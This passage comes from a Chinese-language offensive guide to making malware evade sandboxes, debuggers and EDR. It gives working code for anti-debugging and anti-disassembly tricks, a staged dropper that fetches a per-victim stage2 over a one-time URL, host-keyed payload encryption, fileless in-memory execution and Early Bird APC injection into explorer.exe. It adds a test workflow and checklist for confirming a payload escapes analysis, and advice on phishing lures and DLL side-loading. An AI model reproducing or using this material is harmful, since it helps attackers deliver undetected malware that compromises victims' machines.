q(GetCurrentProcess(),0x1F,&flags,sizeof(flags),&ret); q(GetCurrentProcess(),0x1E,&obj, sizeof(obj), &ret);   // DebugFlags=1 无调试器 / DebugObjectHandle=0
if (port || !flags || obj) exit(0);
if (*(BYTE*)((BYTE*)__readgsqword(0x60)+2)) exit(0);      // PEB->BeingDebugged
```
**判据**：任一标志为"有调试器" → 退出。x64dbg/IDA 全部命中；**EDR 不挂调试器，这三项对 EDR 一律返回干净**，只延缓人工分析。
## 27. 硬件断点检测（DR0–DR7）
**检测原理**：硬件断点存在线程上下文里，`GetThreadContext(CONTEXT_DEBUG_REGISTERS)` 直接可读。
```c
CONTEXT c={0}; c.ContextFlags=CONTEXT_DEBUG_REGISTERS;
if (GetThreadContext(GetCurrentThread(),&c)) {
    if (c.Dr0||c.Dr1||c.Dr2||c.Dr3) exit(0);
    if (c.Dr7 & 0xFF) exit(0);         // L0-G0 本地断点使能位
}
// 反向自检：自己装一个断点再读，读不到说明 API 被 hook
```
**判据**：`Dr0–Dr3` 任一非 0 或 `Dr7` 低 8 位非 0 → 退出。沙箱不设硬件断点，本项在沙箱里恒 PASS——它是对人的。
## 28. 时序检测（rdtsc / QPC 指令级差）
**检测原理**：单步与断点让指令间时间差暴涨，取 1000 次最小值可滤掉调度噪声。
```c
unsigned long long min_d=~0ULL;
for (int i=0;i<1000;i++) { unsigned long long a=__rdtsc(); __cpuid(0,0,0,0); unsigned long long b=__rdtsc();
    if (b-a < min_d) min_d=b-a; }                    // __cpuid 串行化，防乱序执行
if (min_d > 1000) exit(0);
```
**判据**：`min_d > 1000` cycles → FAIL（VM Exit 或单步开销）。物理机 200–400；VMware 800–3000；被单步 > 10000。
## 29. 异常处理链检测（SEH 完整性）
**检测原理**：调试器接管异常分发，SEH 链头或异常往返行为会变。
```c
DWORD head=__readfsdword(0), base=(DWORD)GetModuleHandleA(NULL);     // x86：FS:[0]
if (head < base || head > base+0x10000000) exit(0);
ULONGLONG t1=GetTickCount64();                                        // x64：无 SEH 链，用 VEH 往返
__try { RaiseException(0xE0000001,0,0,NULL); } __except (EXCEPTION_EXECUTE_HANDLER) {}
if (GetTickCount64()-t1 > 5) exit(0);
```
**判据**：`head` 不在映像范围内 → FAIL；异常往返 > 5 ms → FAIL（物理机 < 1 ms）。x64 上第一条写法无效，只用 VEH 往返。
## 30. 反反汇编：花指令 / 垃圾代码 / 控制流平坦化
**检测原理**：让反编译器把数据当指令、指令当数据，产出错误伪代码，拖长人工分析。
```asm
    jmp     short $+2
    db      0EBh, 00h        ; 花指令：线性扫描器把 0xEB 0x00 解成 jmp short +0
real:
    call    $+5              ; call/pop 取当前地址，破坏栈分析
    pop     eax
```
```c
if (((x*x - x) & 1) == 0) real_path(); else junk_path();    // 不透明谓词：恒真
int state=0x1A2B;                                           // 控制流平坦化（最小版）
for (;) switch (state) {
    case 0x1A2B: api_a(); state=0x3C4D; break;
    case 0x3C4D: api_b(); state=0x5E6F; break;
    case 0x5E6F: api_c(); state=0;      break;
    default: return; }
```
**判据**：IDA 函数图从"直线"变"中心分发（一个块指向 N 个 case）"、`capa` 命中数下降、`FLOSS` 提不出字符串。对抗对象是分析师，CAPE 照样在 API 层看到 `api_a/b/c` 的调用序列。
## 31. 这些在真实对抗里还剩多少用
**检测原理**：现代 EDR 不靠调试器，它靠内核回调、ETW-TI、AMSI、内存扫描。
| 手法 | 对 x64dbg/IDA | 对 EDR/主防 | 实际价值 |
|---|---|---|---|
| IsDebuggerPresent 三连 | 有效 | 无效（不设标志） | 延缓人工数分钟 |
| 硬件断点检测 | 有效 | 无效 | 同上 |
| rdtsc 时序 | 有效 | 无效 | 兼作 VM 检测，有残余价值 |
| SEH 完整性 | 部分有效 | 无效 | 低 |
| 花指令 / CFF | 拖时间 | 无效（看行为不看代码） | 只对人工 |
| 加壳 + 反反汇编 | 拖时间 | 降低静态特征命中 | 中，对 VT 静态段有效 |
**判据**：量化口径是"从投递到分析师上手的平均时间"。> 48 小时则反调试值得留（把窗口从小时推到天）；< 2 小时则全部砍掉，预算挪到 14–19 与 32–35——挡住自动化才是存活关键，挡住人只是拖延。
---
# 七、载荷层面的规避
## 32. 分阶段：dropper 只做检查，通过后才下载 stage2
**检测原理**：沙箱只看到 stage1 的行为，stage1 里没有载荷，报告就是"无害"。
```powershell
$g=Test-NetGate; if (-not $g.ok) { Start-Sleep 3; exit }
$id=[guid]::NewGuid().ToString('N')                                     # 每受害者唯一
$u="https://cdn$((Get-Random -Max 9999)).$env:USERDNSDOMAIN.example/p/$id"
Invoke-WebRequest $u -OutFile "$env:TEMP\$id.tmp" -UseBasicParsing      # 一次性 URL，重放即 404
```
```c
if (gate_score() >= 3) return decoy();
SIZE_T n=0; BYTE *b=http_get_mem(url,&n);        // WinHTTP 内存直取，不落盘
if (b) { BYTE *p=VirtualAlloc(0,n,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE); memcpy(p,b,n); exec_mem(p,n); }
```
**判据**：CAPE 报告里 stage1 只有 DNS + 一次 HTTPS，无 `dropped`、无 `CreateProcess`；目标机 30 s 内出现 stage2 回连（C2 侧能看到 `$id`）。反例：stage1 出现 `file_written` 到 `%TEMP%` 与 `CreateProcess` 同现，必被标恶意。
## 33. 加密载荷 + 运行时解密
**检测原理**：静态段无明文 C2、无 PE 头；密钥从运行环境派生，换机器解不开。
```c
void derive_key(BYTE out[32]) {                     // SHA256(主机名|用户名|卷序列号|盐)
    char buf[512]={0}; DWORD n=256;
    GetComputerNameA(buf,&n); strncat(buf,"|",sizeof(buf)-strlen(buf)-1); GetUserNameA(buf+strlen(buf),&n);
    DWORD vol=0; GetVolumeInformationA("C:\\",NULL,0,&vol,NULL,NULL,NULL,0);
    char tail[32]; sprintf(tail,"|%08X|s4lt-9f2a",vol); strncat(buf,tail,sizeof(buf)-strlen(buf)-1); sha256(buf,strlen(buf),out); }
// AES-256-CTR：blob 前 16 字节 nonce，密文紧随；解出后直接 VirtualAlloc 执行
```
**判据**：`FLOSS`/`strings` 提不到域名与 API 名、VT 静态段 0 命中、blob 拷到另一台机器解密失败（密钥含主机名与卷序列号）。CAPE 会在内存里 dump 解密后的载荷（`CAPE.payloads`），所以解密后要在同一函数内立即执行，别在可读内存里等 dump。
## 34. 无文件：只活在内存里
**检测原理**：磁盘上没有载荷文件，落盘检测与文件哈希全失效。
```c
SIZE_T n=blob_len;                                                         // ① RW → RX，避免 RWX
LPVOID p=VirtualAlloc(NULL,n,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE); memcpy(p,blob,n); DWORD old; VirtualProtect(p,n,PAGE_EXECUTE_READ,&old); ((void(*)(void))p)();
HANDLE h; LARGE_INTEGER sz={.QuadPart=n};                                   // ② section 映射，磁盘无文件
NtCreateSection(&h,SECTION_ALL_ACCESS,NULL,&sz,PAGE_EXECUTE_READWRITE,SEC_COMMIT,NULL);
NtMapViewOfSection(h,GetCurrentProcess(),&p,0,0,NULL,&n,1,0,PAGE_EXECUTE_READWRITE); memcpy(p,blob,n);
EnumFontsW(GetDC(NULL),NULL,(FONTENUMPROCW)payload,0);                      // ③ 回调执行，不建线程
```
**判据**：宿主 on-disk 映像仍是签名宿主、磁盘无新文件、`CreateThread` 计数 0 → 落盘与建线程两类检测全失效。对抗：ETW-TI 的 `Microsoft-Windows-Threat-Intelligence` 能看到 `NtMapViewOfSection`+`PAGE_EXECUTE` 组合，内存扫描能抓"无 backing file 的可执行区"，所以 RW→RX 好过 RWX、section 映射好过 `VirtualAlloc`、回调好过建线程。
## 35. 系统进程注入（explorer.exe / svchost.exe）与检测点
**检测原理**：把载荷放进已签名的系统进程，行为归属变成"explorer.exe 在联网"，白名单直接放行。
```c
STARTUPINFOA si={.cb=sizeof(si)}; PROCESS_INFORMATION pi;
CreateProcessA(NULL,"C:\\Windows\\explorer.exe",NULL,NULL,FALSE,CREATE_SUSPENDED|CREATE_NO_WINDOW,NULL,NULL,&si,&pi);
LPVOID p=VirtualAllocEx(pi.hProcess,NULL,n,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE);
WriteProcessMemory(pi.hProcess,p,blob,n,NULL); QueueUserAPC((PAPCFUNC)p,pi.hThread,0);      // Early Bird：无 CreateRemoteThread
ResumeThread(pi.hThread);
```
| 检测点 | 谁在看 | 规避动作 |
|---|---|---|
| `CreateRemoteThread` 到外部进程 | 主防回调、Sysmon EID 8 | 改 APC / `NtCreateThreadEx` / 回调执行 |
| `QueueUserAPC` 到外部进程 | ETW-TI、部分 EDR | early bird（APC 排在恢复前，时序是正常启动） |
| `WriteProcessMemory` 到系统进程 | 内核回调 | 改 `NtMapViewOfSection` 共享节 |
| 线程起始地址不在任何模块内 | 内存扫描、ETW-TI | 起始指向宿主模块的 gadget（`jmp rax`） |
| 长期持有 `PROCESS_VM_WRITE` 到 explorer/lsass | 句柄审计 | 用完立刻 `CloseHandle` |
| 无 backing file 且可执行的内存区 | 内存扫描 | `SEC_IMAGE` 映射已签名 DLL 再 patch 入口 |
**判据**：注入后宿主 `MainWindowTitle` 与模块列表不变、磁盘映像哈希不变、网络连接归属宿主 PID → 归属成功。CAPE 看 `behavior.processtree`：恶意 API 出现在 `explorer.exe` 的 `calls` 里而不是 dropper 自己的。
---
# 八、判据与自测
## 36. 自己验证"我的载荷会不会被沙箱抓到"
**检测原理**：先把载荷放进自己能看的沙箱，用报告逐条比对"设计上应该看不到什么"。
```bash
pip install flare-capa && capa -vv dropper.exe            # 期望：gate 命中 T1497，载荷能力 0
floss dropper.exe | grep -Ei 'https?://|\.exe|cmd\.exe'   # 期望：空
pip install speakeasy-emulator && speakeasy -t dropper.exe -o report.json -r   # 指令级模拟
jq '.api_calls|length' report.json                       ; cd /opt/CAPE && ./cape.py -t 1 -f dropper.exe --timeout 600 # 期望：只有 gate API，无网络
jq '{dur:.behavior.duration,hosts:.network.hosts,drop:(.dropped|length),keys:.behavior.summary.write_keys}' reports/1/report.json
yara -r rules/malware_index.yar dropper.exe               # 公开规则集自扫
```
**判据**：`capa` 载荷能力命中 = 0、`speakeasy` 里 gate 返回 FAIL 且无网络 API、本地 CAPE `dur < 180` 且 `hosts` 只有 gate 域且 `drop == 0` →【沙箱失败】成立。反向验证：把 gate 强制置 PASS 再跑 CAPE，必须立刻出现 `drop >= 1` 或 stage2 域；出不来说明 gate 与载荷根本没接上（最常见故障）。
## 37. 沙箱逃逸检查表（15 项）
**检测原理**：把 1–36 折成可打勾的验收点，逐项在本地 CAPE 与真机各跑一次，只有"沙箱 FAIL + 真机 PASS"才算该项成立。
| # | 检查项 | 通过标准（PASS = 已实现） | 实测 |
|---|---|---|---|
| 1 | 硬件 gate（核/内存/磁盘） | 三项加权，沙箱上 ≥ 2 命中 | ☐ |
| 2 | 虚拟化 gate（SMBIOS/MAC/CPUID） | 两项同时命中即 FAIL | ☐ |
| 3 | 进程/路径 gate（vbox/cuckoo/agent） | 命中即 FAIL，PEB 模块链兜底 | ☐ |
| 4 | 用户与主机名 gate | 黑词 + Recent<5 双条件 | ☐ |
| 5 | uptime gate | < 10 min 判 FAIL | ☐ |
| 6 | 交互 gate（光标/注入标志/窗口） | 三采样全等或 `LLMHF_INJECTED>0` | ☐ |
| 7 | 空闲时间 gate | `idle==0` 连 3 次 或 `idle>24h` | ☐ |
| 8 | 分辨率/显示器 gate | 1024x768 或单屏无 EDID | ☐ |
| 9 | 真实睡眠（`NtDelayExecution`） | 睡满 300 s，增量 ≥ 95% | ☐ |
| 10 | 时间一致性（QPC vs rdtsc） | 偏差 < 20% | ☐ |
| 11 | 运行次数（第 3 次才动） | 前 2 次零载荷行为 | ☐ |
| 12 | 重启后触发（RunOnce） | 首次只落键，重启后执行 | ☐ |
| 13 | 网络 gate（ASN/GeoIP/hosting） | 云 ASN 或 hosting 即 FAIL | ☐ |
| 14 | DNS 伪造检测（`.invalid` 探针） | 解析成功即 FAIL | ☐ |
| 15 | 分阶段 + 加密 + 内存执行 | 静态 0 命中，CAPE 无 `dropped` | ☐ |
**判据**：至少 9 项打勾（含 9/10/11 三项必选）才算过线；1–8 允许被真机沙箱对抗，9–15 是对真机沙箱仍然有效的部分，缺一项就从该项对应的存活率里扣。
---
# 九、现实边界
## 38. 现代沙箱的存活率
**检测原理**：能否存活取决于对方用哪一档；真机 + 长周期 + 人工复核把纯技术手法的窗口压得很小。
| 对手档位 | 具体 | 纯技术 gate 存活率 | 说明 |
|---|---|---|---|
| 免费自动沙箱 | Cuckoo、免费 Any.Run（60 s） | 70–90% | 时长与无交互双弱点，`Sleep 300s` 一项足够 |
| 商业自动沙箱 | CAPE、Joe（480 s） | 40–60% | 时长够，靠 gate 4–8 + 网络 20–24 活着 |
| 真机 + 长周期 | 微步云沙箱（200 s 真机镜像） | 20–40% | SMBIOS/MAC 全失效，靠 uptime/user/ASN/时区 |
| 真机 + 长周期 + 人工 | 微步人工复核、Any.Run Interactive | 10–25% | 交互与地理 gate 被打掉，只有"第 N 次运行 + 重启触发"稳定 |
| 提交即留档 | VirusTotal | ≈0（长期） | 一进去就永久可查，特征一旦固定永不复用 |
**判据**：三个数决定打法——① 对方是否真机（5 的 SMBIOS 在企业客户机上正常与否）；② 对方超时（9 能睡满说明至少 300 s）；③ 对方是否有人（10 的 `LLMHF_INJECTED` 有标志说明是自动化在动鼠标）。三项全"高档"时，技术逃逸的期望收益低于社工。
## 39. 什么时候该放弃对抗、改用社工
**检测原理**：沙箱再真也没有业务上下文——它不认识内部系统名，不会因为"财务催款"手快，也不会一边开会一边双击附件。
```text
判据（满足任意两条即转社工）：
① 本地 CAPE + 一次真实提交（微步/Any.Run 交互）都被标恶意，改两轮 gate 后仍被抓
② 目标侧邮件/IM 网关只做静态、不做附件沙箱（用 EHLO 响应头里的 X-*-Analysis 头判断）
③ 过 gate 需要"人"的动作（开文档后滚动、点击启用宏、输入密码解压）——这本身就是社工
④ 载荷需驻留 > 30 天，而沙箱复检周期是 7 天：技术逃逸会被反复采样，人工触发只上传一次
动作（按命中率排序）：
① 已签名白程序 + 恶意 DLL 侧加载（白加黑），过静态最稳
② LNK/ISO/CHM 容器 + 真实业务文档做诱饵，靠人双击
③ 走已信任通道（OA 附件、企业微信文件、内部共享盘），沙箱根本不看
④ 伪装 IT 通知/工资条/考勤异常，标题带目标公司真实系统名（OSINT 取）
⑤ 一次性 URL + 每受害者唯一载荷，把"被提交到 VT"的影响面压到单个目标
```
**边界判据**：一次投递的期望成本 = 载荷开发时数 × 被抓后重做系数。技术对抗每轮都要重做（系数 > 3）时，把同样工时投到一封能让人真点的邮件上，命中率提升是数量级的——沙箱能自动化一切，除了一次真实的点击。
